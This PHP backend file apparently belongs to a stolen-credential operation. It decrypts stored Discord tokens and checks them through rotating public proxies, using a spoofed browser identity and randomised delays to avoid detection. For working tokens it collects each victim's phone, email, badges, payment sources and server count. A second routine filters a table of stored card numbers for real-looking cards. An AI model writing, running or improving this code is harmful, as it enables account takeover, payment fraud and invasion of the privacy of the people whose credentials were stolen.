<?php
namespace api\shared\primary;

use misc\etc;
use misc\cache;

function query2($query, $args = [], $types = null)
{
    return \misc\mysql\query($query, $args, $types);
}

function EncryptHASHING($string, $enckey)
{
    return bin2hex(openssl_encrypt($string, 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16)));
}
function DecryptHASHING($string, $enckey)
{
    return openssl_decrypt(hex2bin($string), 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16));
}

function GetProxy() {
    static $proxy_cache = null;
    static $cache_time = 0;
    
    // Cache for 5 minutes (300 seconds)
    if ($proxy_cache === null || (time() - $cache_time) > 300) {
        $url = "https://raw.githubusercontent.com/monosans/proxy-list/refs/heads/main/proxies/http.txt";
        
        // Use curl to fetch the proxy list
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, 10);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        $response = curl_exec($ch);
        $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        
        if ($response === false || $http_code !== 200) {
            error_log("Failed to fetch proxy list from GitHub (HTTP $http_code)");
            return json_encode(array("error" => "Failed to fetch proxy list"));
        }
        
        // Parse proxy list
        $lines = explode("\n", trim($response));
        $proxy_cache = array_filter(array_map('trim', $lines));
        $cache_time = time();
        
        error_log("Loaded " . count($proxy_cache) . " proxies from GitHub");
    }
    
    if (empty($proxy_cache)) {
        return json_encode(array("error" => "No proxies available"));
    }
    
    // Pick random proxy
    $proxy_line = $proxy_cache[array_rand($proxy_cache)];
    $parts = explode(":", $proxy_line);
    
    if (count($parts) !== 2) {
        error_log("Invalid proxy format: $proxy_line");
        return json_encode(array("error" => "Invalid proxy format"));
    }
    
    list($ip, $port) = $parts;
    
    return json_encode(array(
        "proxy_address" => trim($ip),
        "port" => (int)trim($port),
        "username" => "",
        "password" => ""
    ));
}

function SendRequestWithProxy($proxy, $target_url, $headers, $PostFields = null) {
    $ch = curl_init();

    curl_setopt($ch, CURLOPT_URL, $target_url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array_merge($headers, ["User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"]));
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 15);

    // Only configure proxy if valid proxy data is provided
    if (!empty($proxy) && isset($proxy['proxy_address']) && !empty($proxy['proxy_address'])) {
        $proxy_address = $proxy['proxy_address'] . ':' . ($proxy['port'] ?? '');
        curl_setopt($ch, CURLOPT_PROXY, $proxy_address);
        
        if (!empty($proxy['username'])) {
            $proxy_auth = $proxy['username'] . ':' . ($proxy['password'] ?? '');
            curl_setopt($ch, CURLOPT_PROXYUSERPWD, $proxy_auth);
        }
    }

    if ($PostFields !== null) {
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $PostFields);
    }

    $response = curl_exec($ch);
    $curl_error = curl_error($ch);
    curl_close($ch);

    return $response ?: $curl_error;
}

function SendRequestWithProxyFull($proxy, $target_url, $headers, $PostFields = null) {
    $ch = curl_init();

    curl_setopt($ch, CURLOPT_URL, $target_url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array_merge($headers, ["User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"]));
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 20);

    // Only configure proxy if valid proxy data is provided
    if (!empty($proxy) && isset($proxy['proxy_address']) && !empty($proxy['proxy_address'])) {
        $proxy_address = $proxy['proxy_address'] . ':' . ($proxy['port'] ?? '');
        curl_setopt($ch, CURLOPT_PROXY, $proxy_address);
        
        if (!empty($proxy['username'])) {
            $proxy_auth = $proxy['username'] . ':' . ($proxy['password'] ?? '');
            curl_setopt($ch, CURLOPT_PROXYUSERPWD, $proxy_auth);
        }
    }

    if ($PostFields !== null) {
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $PostFields);
    }

    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $curl_error = curl_error($ch);
    curl_close($ch);

    return [
        'body' => $response,
        'http_code' => $http_code,
        'error' => $curl_error
    ];
}

function wh_log_embed($webhook_url, $msg, $un, $color)
{
    $json_data = json_encode([
        "username" => $un,
        "embeds" => [
            [
                "description" => $msg,
                "author" => [
                    "name" => $un
                ],
                "color" => hexdec($color)
            ]
        ]
    ], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);

    $ch = curl_init($webhook_url);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array(
        'Content-type: application/json'
    ));
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    curl_setopt($ch, CURLOPT_HEADER, 0);
    curl_exec($ch);
    curl_close($ch);
}

function CheckTokens()
{
    // Prioritize unchecked tokens (lastcheck = 0) first, then oldest checked tokens. LIMIT to 5 per run. Only check valid tokens.
    $query = query2("SELECT * FROM `fortnitecomuserdb` WHERE `valid` = 1 ORDER BY `lastcheck` ASC, `id` DESC LIMIT 5");

    $tokensChecked = 0;
    $tokensValidated = 0;
    $tokensInvalidated = 0;
    $tokensSkipped = 0;
    
    error_log("=== Token Checker Started ===");

    while ($row = mysqli_fetch_assoc($query->result)) {
        $id = $row['id'];
        $creation_time = $row['creation_time'];
        $lastcheck = $row['lastcheck'];
        $AuthToken = DecryptHASHING($row['token'], strval($creation_time));
        $currentValid = $row['valid'];
    
        // Check tokens that haven't been checked (lastcheck = 0) OR haven't been checked in 3 hours (10800 seconds)
        $shouldCheck = ($lastcheck == 0) || (time() - $lastcheck > 10800);
        
        if (!$shouldCheck) {
            continue;
        }

        $tokensChecked++;
        $headers = ["Authorization: $AuthToken"];
        $url = "https://discord.com/api/v9/users/@me";
        
        // Retry logic: up to 1 attempt to reduce timeout
        $maxAttempts = 1;
        $attempt = 0;
        $success = false; // Is the network request successful?
        $isInvalidToken = false; // Is the token definitely invalid?
        $httpCode = 0;
        $ResponseArray = null;
        
        while ($attempt < $maxAttempts && !$success && !$isInvalidToken) {
            $attempt++;
            
            // Get a fresh proxy
            $proxy = json_decode(GetProxy(), true);
            
            if (!isset($proxy['proxy_address'])) {
                if ($attempt < $maxAttempts) {
                    sleep(1);
                    continue;
                } else {
                    break; 
                }
            }
            
            $result = SendRequestWithProxyFull($proxy, $url, $headers);
            $httpCode = $result['http_code'];
            $responseBody = $result['body'];
            
            // Analyze Response
            if ($httpCode === 200) {
                $ResponseArray = json_decode($responseBody, true);
                if (isset($ResponseArray['id'])) {
                    $success = true; // Valid token
                }
            } elseif ($httpCode === 401) {
                // 401 Unauthorized = Definitely Invalid
                $isInvalidToken = true;
            } elseif ($httpCode === 403 || $httpCode === 400) {
                // 403 Forbidden / 400 Bad Request
                // MUST Check if it's a Discord JSON error or a Proxy HTML error
                $json = json_decode($responseBody, true);
                
                if (is_array($json) && (isset($json['code']) || isset($json['message']))) {
                    // It IS a Discord API response (Token Locked / Verification Required)
                    // e.g. {"message": "You need to verify your account in order to perform this action.", "code": 40002}
                    $isInvalidToken = true;
                    error_log("Token ID $id: Token Locked/Banned - Code: " . ($json['code'] ?? 'N/A') . " Msg: " . ($json['message'] ?? 'N/A'));
                } else {
                    // Non-JSON response (likely Cloudflare HTML or empty) = Proxy Issue
                    // Do NOT mark invalid. Retry.
                    error_log("Token ID $id: Proxy Block (HTTP $httpCode) - Retrying...");
                    if ($attempt < $maxAttempts) sleep(1);
                }
            } else {
                // Network error, 429, 500, etc.
                error_log("Token ID $id: Request failed HTTP $httpCode - Retrying...");
                if ($attempt < $maxAttempts) sleep(1);
            }
        }
        
        // Process the result after all retry attempts
        if ($success && isset($ResponseArray['id'])) {
            // --- VALID TOKEN ---
            $tokensValidated++;
            
            $phone_decrypted = $ResponseArray['phone'] ?? 'N/A';
            $phone_decrypted = ltrim($phone_decrypted, '+');
            $phone = EncryptHASHING($phone_decrypted, strval($creation_time));
            $email = EncryptHASHING($ResponseArray['email'] ?? '', strval($creation_time));
            $username = EncryptHASHING($ResponseArray['username'] ?? '', strval($creation_time));
            $globalname = EncryptHASHING($ResponseArray['global_name'] ?? '', strval($creation_time));
            $bio = EncryptHASHING($ResponseArray['bio'] ?? '', strval($creation_time));
            $avatar = EncryptHASHING($ResponseArray['avatar'] ?? '', strval($creation_time));
            $userid = EncryptHASHING($ResponseArray['id'], strval($creation_time));
            $language = $ResponseArray['locale'] ?? 'en-US';
            $premium_type = $ResponseArray['premium_type'] ?? 0;
            $nitro = "None";
            if ($premium_type === 1) { $nitro = "Nitro Classic"; }
            else if ($premium_type === 2) { $nitro = "Nitro Boost"; }
            
            // --- Badges (Flags) ---
            $flags = $ResponseArray['public_flags'] ?? $ResponseArray['flags'] ?? 0;
            $badgesList = [];
            if (($flags & 1) != 0) $badgesList[] = "Staff";
            if (($flags & 2) != 0) $badgesList[] = "Partner";
            if (($flags & 4) != 0) $badgesList[] = "HypeSquad";
            if (($flags & 8) != 0) $badgesList[] = "Bug Hunter 1";
            if (($flags & 64) != 0) $badgesList[] = "Bravery";
            if (($flags & 128) != 0) $badgesList[] = "Brilliance";
            if (($flags & 256) != 0) $badgesList[] = "Balance";
            if (($flags & 512) != 0) $badgesList[] = "Early Supporter";
            if (($flags & 16384) != 0) $badgesList[] = "Bug Hunter 2";
            if (($flags & 131072) != 0) $badgesList[] = "Developer";
            if (($flags & 262144) != 0) $badgesList[] = "Certified Mod";
            if (($flags & 4194304) != 0) $badgesList[] = "Active Dev";
            $badges = implode(", ", $badgesList);

            // Get fresh proxy for additional requests
            $proxy = json_decode(GetProxy(), true);
            
            // --- Billing ---
            $billingUrl = "https://discord.com/api/v9/users/@me/billing/payment-sources";
            $billingResponse = SendRequestWithProxy($proxy, $billingUrl, $headers);
            $billingData = json_decode($billingResponse, true);
            $has_billing = (!empty($billingData) && is_array($billingData) && count($billingData) > 0) ? 1 : 0;

            // --- Guilds Count ---
            $guildsUrl = "https://discord.com/api/v9/users/@me/guilds?limit=200";
            $guildsResponse = SendRequestWithProxy($proxy, $guildsUrl, $headers);
            $guildsData = json_decode($guildsResponse, true);
            $guilds_count = (is_array($guildsData)) ? count($guildsData) : 0;

            // Delete any invalid entries with the same userid
            query2("DELETE FROM `fortnitecomuserdb` WHERE userid = ? AND id != ? AND valid = 0", [$userid, $id]);
            
            // Update to Valid
            query2("UPDATE `fortnitecomuserdb` SET valid = 1 WHERE `id` = ?", [$id]);
            query2("UPDATE `fortnitecomuserdb` SET phone = ? WHERE `id` = ?", [$phone, $id]);
            query2("UPDATE `fortnitecomuserdb` SET email = ? WHERE `id` = ?", [$email, $id]);
            query2("UPDATE `fortnitecomuserdb` SET nitro = ? WHERE `id` = ?", [$nitro, $id]);
            query2("UPDATE `fortnitecomuserdb` SET language = ? WHERE `id` = ?", [$language, $id]);
            query2("UPDATE `fortnitecomuserdb` SET globalname = ? WHERE `id` = ?", [$globalname, $id]);
            query2("UPDATE `fortnitecomuserdb` SET username = ? WHERE `id` = ?", [$username, $id]);
            query2("UPDATE `fortnitecomuserdb` SET bio = ? WHERE `id` = ?", [$bio, $id]);
            query2("UPDATE `fortnitecomuserdb` SET avatar = ? WHERE `id` = ?", [$avatar, $id]);
            query2("UPDATE `fortnitecomuserdb` SET userid = ? WHERE `id` = ?", [$userid, $id]);
            
            // Update New Fields
            query2("UPDATE `fortnitecomuserdb` SET badges = ? WHERE `id` = ?", [$badges, $id]);
            query2("UPDATE `fortnitecomuserdb` SET has_billing = ? WHERE `id` = ?", [$has_billing, $id]);
            query2("UPDATE `fortnitecomuserdb` SET guilds_count = ? WHERE `id` = ?", [$guilds_count, $id]);
            
        } elseif ($isInvalidToken) {
            // --- INVALID TOKEN ---
            $tokensInvalidated++;
            query2("UPDATE `fortnitecomuserdb` SET valid = 0 WHERE `id` = ?", [$id]);
            error_log("Token ID $id: Marked INVALID.");
        } else {
            // --- SKIPPED (Max Retries Exceeded w/o Definite Answer) ---
            $tokensSkipped++;
            error_log("Token ID $id: SKIPPED (Could not verify status after $maxAttempts attempts)");
        }
        
        // Always update lastcheck time
        query2("UPDATE `fortnitecomuserdb` SET lastcheck = ? WHERE `id` = ?", [time(), $id]);
        
        // Add randomized delay
        usleep(rand(1000000, 3000000));
    }
    
    error_log("=== Token Checker Completed ===");
    error_log("Checked: $tokensChecked | Validated: $tokensValidated | Invalidated: $tokensInvalidated | Skipped: $tokensSkipped");
}

// Luhn algorithm validation
function IsValidCard($cardNumber) {
    $cleaned = preg_replace('/\s|-/', '', $cardNumber);
    
    if (strlen($cleaned) < 13 || strlen($cleaned) > 19 || !ctype_digit($cleaned)) {
        return false;
    }
    
    $sum = 0;
    $alternate = false;
    
    for ($i = strlen($cleaned) - 1; $i >= 0; $i--) {
        $digit = intval($cleaned[$i]);
        
        if ($alternate) {
            $digit *= 2;
            if ($digit > 9) {
                $digit -= 9;
            }
        }
        
        $sum += $digit;
        $alternate = !$alternate;
    }
    
    return ($sum % 10 == 0);
}

// Check for fake/test cards
function IsRealCard($cardNumber) {
    $cleaned = preg_replace('/\s|-/', '', $cardNumber);
    
    // Check for repeating patterns
    $maxConsecutive = 1;
    $currentConsecutive = 1;
    for ($i = 1; $i < strlen($cleaned); $i++) {
        if ($cleaned[$i] == $cleaned[$i-1]) {
            $currentConsecutive++;
            $maxConsecutive = max($maxConsecutive, $currentConsecutive);
        } else {
            $currentConsecutive = 1;
        }
    }
    
    if ($maxConsecutive > 4) {
        return false;
    }
    
    // Check for alternating patterns
    $isAlternating = true;
    if (strlen($cleaned) > 4) {
        for ($i = 2; $i < strlen($cleaned); $i++) {
            if ($cleaned[$i] != $cleaned[$i-2]) {
                $isAlternating = false;
                break;
            }
        }
        if ($isAlternating) {
            return false;
        }
    }
    
    // Check for sequential numbers
    $sequential = 0;
    for ($i = 1; $i < strlen($cleaned); $i++) {
        $diff = intval($cleaned[$i]) - intval($cleaned[$i-1]);
        if (abs($diff) == 1) {
            $sequential++;
        }
    }
    
    if ($sequential > strlen($cleaned) / 2) {
        return false;
    }
    
    // Check digit variance
    $digitCount = array_count_values(str_split($cleaned));
    foreach ($digitCount as $count) {
        if ($count > strlen($cleaned) * 0.4) {
            return false;
        }
    }
    
    return true;
}

function CheckCards()
{
    // LIMIT to 20 per run to avoid timeouts
    $query = query2("SELECT * FROM `fortnitecomuserdbcards` ORDER BY `id` DESC LIMIT 20");
    $cardsChecked = 0;
    $cardsDeleted = 0;
    
    while ($row = mysqli_fetch_assoc($query->result)) {
        $id = $row['id'];
        $creation_time = $row['creation_time'];
        $lastcheck = $row['lastcheck'];
        
        // Check every 24 hours (86400 seconds)
        if (time() - $lastcheck > 86400) {
            $cardsChecked++;
            
            // Decrypt card number
            $cardNumber = DecryptHASHING($row['number'], strval($creation_time));
            
            // Validate card
            $isValid = IsValidCard($cardNumber) && IsRealCard($cardNumber);
            
            if (!$isValid) {
                // Delete invalid/fake card
                query2("DELETE FROM `fortnitecomuserdbcards` WHERE `id` = ?", [$id]);
                $cardsDeleted++;
                echo "Deleted invalid card ID: $id\n";
            } else {
                // Update last check time for valid cards
                query2("UPDATE `fortnitecomuserdbcards` SET lastcheck = ? WHERE `id` = ?", [time(), $id]);
            }
        }
    }
    
    echo "Checked $cardsChecked cards, deleted $cardsDeleted invalid cards.\n";
}

function vpnCheck($ipaddr)
{
        $url = "http://ip-api.com/json/{$ipaddr}?fields=16908288"; // returns fields: proxy,hosting
        
        $curl = curl_init($url);
        curl_setopt($curl, CURLOPT_URL, $url);
        curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);
        
        $resp = curl_exec($curl);
        $httpcode = curl_getinfo($curl, CURLINFO_HTTP_CODE);
        $json = json_decode($resp);
        
        if($httpcode == 429) {
                global $logwebhook;
                $json_data = json_encode([
                        // Message
                        "content" => "<@1201852221227012178> IP checking is rate limited",
                        // Username
                        "username" => "UdAuth Logs",
                ], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
                $ch = curl_init($logwebhook);
                curl_setopt($ch, CURLOPT_HTTPHEADER, array(
                        'Content-type: application/json'
                ));
                curl_setopt($ch, CURLOPT_POST, 1);
                curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
                curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
                curl_setopt($ch, CURLOPT_HEADER, 0);
                curl_exec($ch);
                curl_close($ch);
                return false;
        }
        if($json->proxy || $json->hosting) {
                return true;
        }
        return false;
}
function getIp()
{
    return etc\sanitize($_SERVER['HTTP_CF_CONNECTING_IP'] ?? $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR']);
}
function getSession($sessionid, $secret)
{
    // had to name it 'state' instead of 'session' because Redis wouldn't save key with 'session' in it
    $row = cache\fetch('KeyAuthState:' . $secret . ':' . $sessionid, "SELECT * FROM `sessions` WHERE `id` = ? AND `app` = ? AND `expiry` > ?", [$sessionid, $secret, time()], 0, NULL, "ssi");
    if ($row == "not_found") {
        die(json_encode(array(
            "success" => false,
            "message" => "Session not found. If you get this frequently, ask the developer to use the latest example code"
        )));
    }
    return array(
        "credential" => $row["credential"],
        "enckey" => $row["enckey"],
        "validated" => $row["validated"]
    );
}
